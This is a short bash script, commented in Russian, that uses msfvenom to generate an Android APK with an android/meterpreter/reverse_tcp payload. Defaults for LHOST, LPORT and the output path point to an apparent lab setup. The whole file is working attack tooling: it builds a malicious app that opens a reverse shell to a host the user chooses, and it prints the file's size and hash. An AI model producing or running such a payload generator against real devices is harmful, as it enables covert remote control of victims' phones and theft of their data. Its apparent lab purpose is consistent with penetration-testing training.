#!/usr/bin/env bash
# Генерирует Android APK с полезной нагрузкой meterpreter/reverse_tcp.
# Использование: generate-apk.sh [LHOST] [LPORT] [путь_к_apk]
set -euo pipefail

LHOST="${1:-10.0.2.2}"
LPORT="${2:-4444}"
OUT="${3:-/lab/out/andro.apk}"

mkdir -p "$(dirname "$OUT")"
rm -f "$OUT"

echo "[*] Генерация полезной нагрузки android/meterpreter/reverse_tcp"
echo "[*] LHOST=$LHOST LPORT=$LPORT"
echo "[*] Выходной файл: $OUT"

msfvenom -p android/meterpreter/reverse_tcp \
    LHOST="$LHOST" LPORT="$LPORT" \
    -o "$OUT"

ls -lh "$OUT"
sha256sum "$OUT"
